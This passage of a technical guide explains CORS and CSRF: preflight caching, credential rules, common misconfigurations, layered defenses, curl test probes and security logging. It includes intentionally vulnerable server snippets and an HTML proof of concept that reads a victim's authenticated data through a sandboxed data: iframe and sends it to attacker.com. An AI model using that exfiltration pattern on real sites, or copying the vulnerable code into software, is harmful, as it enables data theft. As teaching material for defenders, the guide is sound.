    Page->>UA: fetch('https://api.example.com/data',<br/>{ method:'POST', credentials:'include',<br/>headers:{'Content-Type':'application/json',<br/>'X-CSRF-Token':'...'} })
    Note over UA: Non-simple request<br/>(custom header + JSON body)

    alt No cached preflight
        UA->>API: OPTIONS /data<br/>Origin: https://app.example.com<br/>Access-Control-Request-Method: POST<br/>Access-Control-Request-Headers: content-type, x-csrf-token
        API-->>UA: 204 No Content<br/>Access-Control-Allow-Origin: https://app.example.com<br/>Access-Control-Allow-Methods: POST<br/>Access-Control-Allow-Headers: content-type, x-csrf-token<br/>Access-Control-Allow-Credentials: true<br/>Access-Control-Max-Age: 7200<br/>Vary: Origin
        Note over UA: Cache preflight result for<br/>(origin, URL, credentials mode)
    else Preflight cached and unexpired
        Note over UA: Skip OPTIONS
    end

    UA->>API: POST /data<br/>Origin: https://app.example.com<br/>Cookie: __Host-session=...<br/>X-CSRF-Token: ...
    API-->>UA: 200 OK<br/>Access-Control-Allow-Origin: https://app.example.com<br/>Access-Control-Allow-Credentials: true<br/>Vary: Origin
    UA-->>Page: response readable to JS
```

*CORS preflight followed by the actual request, with the browser caching the preflight result keyed on (origin, URL, credentials mode) until Access-Control-Max-Age expires.*

### CORS response headers

| Header | Purpose | Required when |
| --- | --- | --- |
| `Access-Control-Allow-Origin` | The origin permitted to read the response | Always for CORS reads |
| `Access-Control-Allow-Methods` | Methods permitted beyond simple | Preflight responses |
| `Access-Control-Allow-Headers` | Non-safelisted request headers permitted | Preflight responses |
| `Access-Control-Allow-Credentials` | Whether the response is readable when credentials (cookies, HTTP auth) are attached | Whenever the request used `credentials: 'include'` |
| `Access-Control-Expose-Headers` | Response headers JavaScript may read beyond the safelist | Optional |
| `Access-Control-Max-Age` | Preflight cache lifetime in seconds | Optional |

### Credentials and wildcards

Per the [Fetch standard](https://fetch.spec.whatwg.org/#cors-protocol-and-credentials),
`*` stops being a wildcard once a request carries credentials. In
`Access-Control-Allow-Origin` it fails the CORS check; in `Allow-Headers`,
`Allow-Methods` and `Expose-Headers` it is read as a literal name.

```http title="INVALID — wildcard with credentials"
Access-Control-Allow-Origin: *
Access-Control-Allow-Credentials: true
```

```http title="VALID — explicit origin with credentials"
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Credentials: true
Vary: Origin
```

When you reflect the `Origin` request header back as `Allow-Origin` (the
allowlist pattern), include `Vary: Origin` so intermediate caches don't
serve a response permitted for one origin to a different one[^vary-origin].

[^vary-origin]: [MDN — Vary](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Vary).

### The CORS preflight cache

`Access-Control-Max-Age` advertises how long the browser may cache a
preflight result. The actual cap is browser-defined and considerably tighter
than what most servers send:

| Browser | Documented cap | Source |
| --- | --- | --- |
| Chromium ≥ v76 (Chrome, Edge, Opera) | 7200 s (2 h) | [Chromium source via MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Max-Age) |
| Chromium &lt; v76 | 600 s (10 min) | Chromium source |
| Firefox | 86400 s (24 h) | [Firefox source via MDN](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Max-Age) |
| Safari (WebKit) | 600 s (10 min) | [WebKit source](https://github.com/WebKit/WebKit/blob/main/Source/WebCore/loader/CrossOriginPreflightResultCache.cpp) |

The default when the header is missing is 5 seconds[^max-age-default]. Cache
entries are keyed on the requesting origin and URL, with an entry per allowed
method and header name, and a preflight made for `credentials: 'omit'` is not
reused for `credentials: 'include'`. Setting
`Access-Control-Max-Age: 86400` is harmless on Chromium (it'll be capped at
7200) but worth being aware of when you're trying to predict load.

[^max-age-default]: [Fetch Standard — CORS protocol](https://fetch.spec.whatwg.org/#http-access-control-max-age).

## CORS misconfigurations and attacks

Most CORS bugs take one of a few shapes. James Kettle's
[Exploiting CORS misconfigurations](https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties)
at PortSwigger is still the best tour of them.

### Reflected origin

The server reflects whatever `Origin` header arrived, with credentials.

```javascript title="VULNERABLE: reflects any origin"
app.use((req, res, next) => {
  if (req.headers.origin) {
    res.setHeader("Access-Control-Allow-Origin", req.headers.origin)
    res.setHeader("Access-Control-Allow-Credentials", "true")
  }
  next()
})
```

Any attacker page can fetch authenticated responses. Fix by validating
against an explicit set:

```javascript title="SECURE: explicit allowlist"
const ALLOWED_ORIGINS = new Set([
  "https://app.example.com",
  "https://staging.example.com",
])

app.use((req, res, next) => {
  res.vary("Origin")
  const origin = req.headers.origin
  if (origin && ALLOWED_ORIGINS.has(origin)) {
    res.setHeader("Access-Control-Allow-Origin", origin)
    res.setHeader("Access-Control-Allow-Credentials", "true")
  }
  next()
})
```

### Trusting `null`

Browsers send `Origin: null` from
[sandboxed iframes (without `allow-same-origin`)](https://html.spec.whatwg.org/multipage/iframe-embed-object.html#attr-iframe-sandbox),
`data:` URLs, `file:` pages, and after some cross-origin redirects. Any
attacker page can create the first two.

```http title="VULNERABLE: trusting null with credentials"
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

StackStorm's web UI had this class of bug
([CVE-2019-9580](https://nvd.nist.gov/vuln/detail/CVE-2019-9580), fixed in 2.9.3
and 2.10.3). The exploit pattern, which needs the victim's cookie to be
sendable cross-site (`SameSite=None`):

```html title="attacker.com — exfil via sandboxed iframe + data: URI"
<iframe
  sandbox="allow-scripts allow-top-navigation allow-forms"
  src="data:text/html,<script>
    fetch('https://api.vulnerable.com/user/data', { credentials: 'include' })
      .then(r => r.json())
      .then(d => navigator.sendBeacon('https://attacker.com/collect', JSON.stringify(d)))
  </script>">
</iframe>
```

Never allowlist the literal `null`. If a workflow truly needs `null`-origin
access (some local-dev tooling), restrict it to non-credentialed,
non-sensitive endpoints.

### Origin-validation regex bypass

A regex without an end-anchor is the classic foot-gun:

```javascript title="VULNERABLE: missing $ anchor"
const allowed = /^https:\/\/.*\.example\.com/
if (allowed.test(origin)) {
  res.setHeader("Access-Control-Allow-Origin", origin)
}
// Bypassed by https://app.example.com.attacker.com, which matches the regex
```

Prefer literal-set comparisons (`Set.has`) over regex. If you must use a
regex, anchor both ends and constrain character classes:

```javascript title="SECURE: anchored regex"
const allowed = /^https:\/\/[a-z0-9-]+\.example\.com$/
```

### Subdomain wildcards

Allowlisting `*.example.com` makes you only as strong as the weakest
subdomain. Subdomain takeover (DNS records pointing at decommissioned cloud
services) lets an attacker take an apparent `example.com` subdomain and
inherit your CORS trust. A sloppy pattern can also admit lookalikes such as
`evil-example.com`. Mitigate with:

- Explicit allowlist of in-use subdomains, regenerated from infrastructure-as-code.
- DNS hygiene: an automated audit that flags CNAMEs to deprovisioned services.
- Refuse `Origin` values whose hostname does not match a known label.

## Adjacent browser security headers

CSRF and CORS sit inside a wider browser security header surface. The following controls are frequently confused with CSRF / CORS and live alongside them; treat them as *separate* layers with distinct threat models.

| Header / mechanism                          | Threat it addresses                                                                                                                       | Relationship to CSRF / CORS                                                                                                |
| ------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------- |
| `X-Frame-Options` (legacy)                  | Clickjacking — your page rendered inside an attacker iframe                                                                                | CSRF tokens do not help: the framed page submits its own valid token when the user is tricked into clicking |
| `Content-Security-Policy: frame-ancestors`  | Modern, finer-grained replacement for `X-Frame-Options`[^csp-fa]                                                                           | Same as above; superset, supports allowlists                                                                               |
| `Content-Security-Policy` (script-src etc.) | XSS, code injection                                                                                                                       | Reduces the XSS attack surface that defeats SameSite + CSRF tokens                                                         |
| `Cross-Origin-Opener-Policy` (COOP)         | Cross-origin window references and Spectre-class side-channels[^coop]                                                                      | Prevents `window.opener` exfil; orthogonal to cookie attachment                                                            |
| `Cross-Origin-Embedder-Policy` (COEP)       | Forces sub-resources to opt in via CORP/CORS so the page can be cross-origin isolated[^coep]                                               | Required to enable `crossOriginIsolated` (and `SharedArrayBuffer`); does not gate cookie attachment                        |
| `Cross-Origin-Resource-Policy` (CORP)       | Blocks no-CORS cross-origin loading of *your* resource by other documents (e.g. via `<img>`, `<script>`)[^corp]                              | Protects against speculative-execution / Spectre leaks of response *bytes*, not against CSRF writes                        |

The COOP / COEP / CORP triad delivers *cross-origin isolation* — a stronger isolation context that re-enables high-resolution timers and `SharedArrayBuffer` while making cross-origin leaks (Spectre, side-channels) much harder. It does not replace CORS, SameSite, or CSRF tokens; it adds a separate boundary at the document and resource level.

[^csp-fa]: [MDN — `Content-Security-Policy: frame-ancestors`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/frame-ancestors).
[^coop]: [web.dev — Cross-Origin-Opener-Policy](https://web.dev/articles/why-coop-coep#coop) and [HTML Standard §7.3](https://html.spec.whatwg.org/multipage/origin.html#cross-origin-opener-policies).
[^coep]: [web.dev — Cross-Origin-Embedder-Policy](https://web.dev/articles/why-coop-coep#coep).
[^corp]: [Fetch Standard — Cross-Origin-Resource-Policy](https://fetch.spec.whatwg.org/#cross-origin-resource-policy-header).

## Defense-in-depth blueprint

For a typical SPA + JSON API, compose the layers:

```mermaid
%% Diagram: CSRF Defense-in-Depth Layers
%% Type: flowchart
%%{init: {'htmlLabels': false}}%%
flowchart TB
    Req["Cross-site state-changing request<br/>arrives at the server"]

    L1["Layer 1 - Browser<br/>SameSite=Strict / Lax cookies<br/>Blocks: most cross-site attachment<br/>Bypassed by: same-site XSS, subdomain takeover"]
    L2["Layer 2 - Server<br/>Synchronizer or signed double-submit token<br/>Blocks: forged requests without token<br/>Bypassed by: XSS that can read tokens"]
    L3["Layer 3 - Server<br/>Origin / Referer allowlist<br/>Blocks: cross-site requests carrying wrong Origin<br/>Weak spot: requests with neither header"]
    L4["Layer 4 - Server<br/>Sec-Fetch-Site / -Mode / -Dest filtering<br/>Blocks: cross-site fetches to sensitive endpoints<br/>Bypassed by: legacy browsers without Fetch Metadata"]
    Allow["Request authorized<br/>(passed all layers)"]
    Deny["403 + structured security log<br/>(layer that rejected, fetch-site, origin)"]

    Req --> L1
    L1 -- "passes" --> L2
    L2 -- "passes" --> L3
    L3 -- "passes" --> L4
    L4 -- "passes" --> Allow

    L1 -. "blocks" .-> Deny
    L2 -. "blocks" .-> Deny
    L3 -. "blocks" .-> Deny
    L4 -. "blocks" .-> Deny
```

*Defense-in-depth: each layer blocks a different class of attack and has a different bypass; only the combination is robust.*

### Cookie defaults to start from

```http
Set-Cookie: __Host-session=...; Secure; HttpOnly; SameSite=Strict; Path=/
Set-Cookie: __Host-csrf=...;     Secure; HttpOnly; SameSite=Strict; Path=/
```

| Attribute | Purpose | Hard requirement |
| --- | --- | --- |
| `__Host-` prefix | Forbids subdomain overwrite | Requires `Secure`, `Path=/`, no `Domain` |
| `Secure` | TLS only | Mandatory for production |
| `HttpOnly` | No JS access | Mandatory for the session cookie; for the CSRF cookie when the token reaches the page another way |
| `SameSite=Strict` | No cross-site attachment | Default for sessions and tokens |
| `Path=/` | Cookie is application-scoped | Required by `__Host-` |

If you must support cross-site embeds, the only safe relaxation is
`SameSite=None; Secure` for the *embedded* cookie, with the CSRF defense
upgraded accordingly.

### CSRF defense layers

1. **Browser layer.** `SameSite=Strict` (or `Lax` if you must allow top-level navigations from outside).
2. **Server layer A — token.** Synchronizer for stateful apps; signed double-submit (`__Host-` cookie + matching header) for stateless apps.
3. **Server layer B — origin.** Allowlist `Origin`; reject `null` and missing on state-changing methods.
4. **Server layer C — Fetch Metadata.** Reject `Sec-Fetch-Site: cross-site` for non-public endpoints; allow `none` for direct user navigations.

### CORS defaults to start from

```javascript title="cors.ts"
const corsOptions = {
  origin: (origin, cb) => {
    const ALLOWED = new Set([
      "https://app.example.com",
      "https://admin.example.com",
    ])
    if (!origin) return cb(null, true) // same-origin GET or a non-browser client
    return ALLOWED.has(origin) ? cb(null, true) : cb(new Error("CORS blocked"))
  },
  methods: ["GET", "POST", "PUT", "DELETE"],
  allowedHeaders: ["Content-Type", "Authorization", "X-CSRF-Token"],
  exposedHeaders: ["X-Request-Id"],
  credentials: true,
  maxAge: 7200,
  optionsSuccessStatus: 204,
}

// cors only adds Vary for allowed origins, so set it for every response
app.use((req, res, next) => {
  res.vary("Origin")
  next()
})
app.use(cors(corsOptions))
```

Operational checklist:

- [ ] Never `*` with `credentials: true`.
- [ ] Validate `Origin` against an explicit allowlist; never reflect blindly.
- [ ] Treat `Origin: null` as hostile; never allow with credentials.
- [ ] Always include `Vary: Origin` when responses depend on `Origin`.
- [ ] Cap `maxAge` to a value the browser will actually honour (≤ 7200 for Chromium, ≤ 86400 for Firefox, ≤ 600 for Safari).
- [ ] Minimize `Access-Control-Expose-Headers` to what JS truly needs.
- [ ] Audit subdomain DNS regularly to prevent takeover-driven CORS bypasses.

## Testing and monitoring

### Manual probes

```bash title="reject-without-token"
curl -i -X POST https://app.example.com/api/transfer \
  -H "Cookie: __Host-session=valid_session" \
  -H "Content-Type: application/json" \
  -d '{"amount":100}'
# Expected: 403 (CSRF token missing)
```

```bash title="reject-wrong-origin"
curl -i -X POST https://app.example.com/api/transfer \
  -H "Cookie: __Host-session=valid_session" \
  -H "Origin: https://attacker.com" \
  -H "Content-Type: application/json" \
  -d '{"amount":100}'
# Expected: 403 (origin not in allowlist)
```

```bash title="preflight-shape"
curl -i -X OPTIONS https://api.example.com/data \
  -H "Origin: https://attacker.com" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: x-csrf-token"
# Expected: no Access-Control-Allow-Origin header for attacker.com
```

```bash title="reject-null-origin"
curl -i https://api.example.com/data -H "Origin: null"
# Expected: no Access-Control-Allow-Origin: null
```

### Telemetry

Log every 403 attributable to a security check. Useful fields: `Origin`,
`Referer`, `Sec-Fetch-Site`, `Sec-Fetch-Mode`, the rule that fired, the
session id, the source IP, and the user-agent.

```javascript title="security-event-logger.ts"
function securityEventLogger(req, res, next) {
  const originalEnd = res.end
  res.end = function (...args) {
    if (res.statusCode === 403) {
      logger.warn("security_block", {
        reason: res.locals.securityBlockReason,
        ip: req.ip,
        origin: req.headers.origin || null,
        referer: req.headers.referer || null,
        sec_fetch_site: req.headers["sec-fetch-site"] || null,
        sec_fetch_mode: req.headers["sec-fetch-mode"] || null,
        path: req.path,
        method: req.method,
        ua: req.headers["user-agent"],
      })
    }
    originalEnd.apply(this, args)
  }
  next()
}
```

Useful alerts:

- Spike in CSRF token failures from a single session — rotation bug or in-progress attack.
- Repeated `Origin: null` from credentialed requests — exploitation probing.
- Burst of preflight failures from a single IP — CORS attack reconnaissance.
- Sustained `Sec-Fetch-Site: cross-site` POSTs to non-public endpoints — pre-attack scanning.

## Practical takeaways

- Treat CSRF and CORS as *separate problems*. CORS does not stop CSRF; SameSite does not control cross-origin reads.
- Default cookies to `__Host-…; Secure; HttpOnly; SameSite=Strict; Path=/`. Only relax with a documented reason and a compensating control.
- Combine SameSite (browser) + signed double-submit token (server) + `Origin` allowlist (server) + Fetch Metadata (modern server) — the layers cover each other's gaps, though none of them survives XSS on your own origin.
- For CORS, allowlist origins explicitly, never reflect, never trust `null` with credentials, always set `Vary: Origin`, and accept that browsers will cap `Access-Control-Max-Age` lower than you set it.
- Monitor 403s with full request context. Most CSRF/CORS exploitation surfaces as quiet anomalies in the security log before it surfaces as data loss.

## Appendix

### Prerequisites

- HTTP cookie mechanics and `Set-Cookie` attribute syntax.
- Same-origin policy and the (scheme, host, port) origin tuple.
- HMAC, constant-time comparison, and basic random-number sourcing.

### Terminology

| Term | Definition |
| --- | --- |
| **CSRF** | Cross-Site Request Forgery — exploits ambient cookie attachment to issue authenticated requests the user did not intend. |
| **CORS** | Cross-Origin Resource Sharing — browser protocol for opting out of SOP read restrictions. |
| **SOP** | Same-Origin Policy — default browser policy isolating cross-origin reads. |
| **SameSite** | Cookie attribute controlling cross-site request inclusion (`Strict` / `Lax` / `None`). |
| **Lax-allowing-unsafe** | Enforcement mode for default-`Lax` cookies allowing cross-site top-level POST navigations within ~2 minutes of cookie creation. |
| **Preflight** | OPTIONS request the browser sends to confirm the target permits a non-simple cross-origin request. |
| **Fetch Metadata** | `Sec-Fetch-*` request headers describing the request's initiator context. |
| **Registrable domain** | Public-suffix-derived eTLD+1; the unit "same-site" cares about. |

### References

**Specifications**

- [RFC 10025: Cookies: HTTP State Management Mechanism](https://www.rfc-editor.org/rfc/rfc10025.html) (December 2026)
- [WHATWG Fetch Standard](https://fetch.spec.whatwg.org/) — CORS protocol, simple-request criteria, forbidden header names
- [W3C Fetch Metadata Request Headers](https://www.w3.org/TR/fetch-metadata/) (Working Draft)

**Vendor and standards documentation**

- [OWASP CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)
- [MDN — CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS)
- [MDN — Set-Cookie / SameSite](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#samesitesamesite-value)
- [MDN — `Access-Control-Max-Age`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Access-Control-Max-Age)
- [web.dev — SameSite cookies explained](https://web.dev/articles/samesite-cookies-explained)
- [web.dev — Protect your resources with Fetch Metadata](https://web.dev/articles/fetch-metadata)
- [Chromium SameSite Updates](https://www.chromium.org/updates/same-site/)
- [MDN — Cookies Having Independent Partitioned State (CHIPS)](https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Privacy_sandbox/Partitioned_cookies)
- [Privacy Sandbox — CHIPS](https://privacysandbox.google.com/cookies/chips)
- [web.dev — Why you need cross-origin isolated for powerful features (COOP / COEP)](https://web.dev/articles/why-coop-coep)
- [Fetch Standard — Cross-Origin-Resource-Policy](https://fetch.spec.whatwg.org/#cross-origin-resource-policy-header)
- [RFC 6454 — The Web Origin Concept](https://datatracker.ietf.org/doc/html/rfc6454)

**Security research**

- [PortSwigger — Cross-origin resource sharing (CORS)](https://portswigger.net/web-security/cors)
- [PortSwigger — Bypassing SameSite cookie restrictions](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions)
- [PortSwigger Research — Exploiting CORS misconfigurations for Bitcoins and bounties](https://portswigger.net/research/exploiting-cors-misconfigurations-for-bitcoins-and-bounties)
- [CVE-2019-9580 — StackStorm st2web `null` origin CORS bypass](https://nvd.nist.gov/vuln/detail/CVE-2019-9580)
